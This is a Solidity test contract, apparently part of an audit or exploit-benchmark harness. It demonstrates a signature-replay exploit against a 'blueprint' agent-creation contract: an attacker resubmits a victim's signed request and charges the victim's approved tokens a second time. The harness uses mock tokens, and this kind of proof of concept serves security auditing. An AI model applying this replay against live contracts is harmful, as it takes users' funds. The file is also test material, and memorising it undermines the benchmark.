// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_439_L08_r1 is ExhibitHarness {
    address bob;
    address alice;
    uint256 constant BOB_PK = 0xB0B;
    bytes32 constant PROJ_ID = keccak256("replay-project");
    string constant BASE64_PROPOSAL = "proposal";
    string constant SERVER_URL = "app.crestal.network";
    address constant PRIVATE_WORKER = address(0x1234);
    uint256 constant COST = 100e18;

    function _setup() private {
        bob = vm.addr(BOB_PK);
        alice = vm.addr(0xA11CE);

        _victim(bob);
        _attacker(alice);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        mockToken.mint(bob, 1000e18);
        vm.prank(bob);
        mockToken.approve(address(blueprint), type(uint256).max);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _signature() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJ_ID, BASE64_PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(BOB_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _setup();
        bytes memory sig = _signature();

        vm.prank(alice);
        blueprint.createAgentWithTokenWithSig(
            PROJ_ID, BASE64_PROPOSAL, PRIVATE_WORKER, SERVER_URL, address(mockToken), sig
        );

        assertEq(mockToken.balanceOf(bob), 1000e18 - COST, "first charge mismatch");

        vm.prank(alice);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
                PROJ_ID, BASE64_PROPOSAL, PRIVATE_WORKER, SERVER_URL, address(mockToken), sig
            )
        );
        assertTrue(ok, "exact signature replay failed");
        assertEq(mockToken.balanceOf(bob), 1000e18 - 2 * COST, "replay did not charge twice");
    }
}
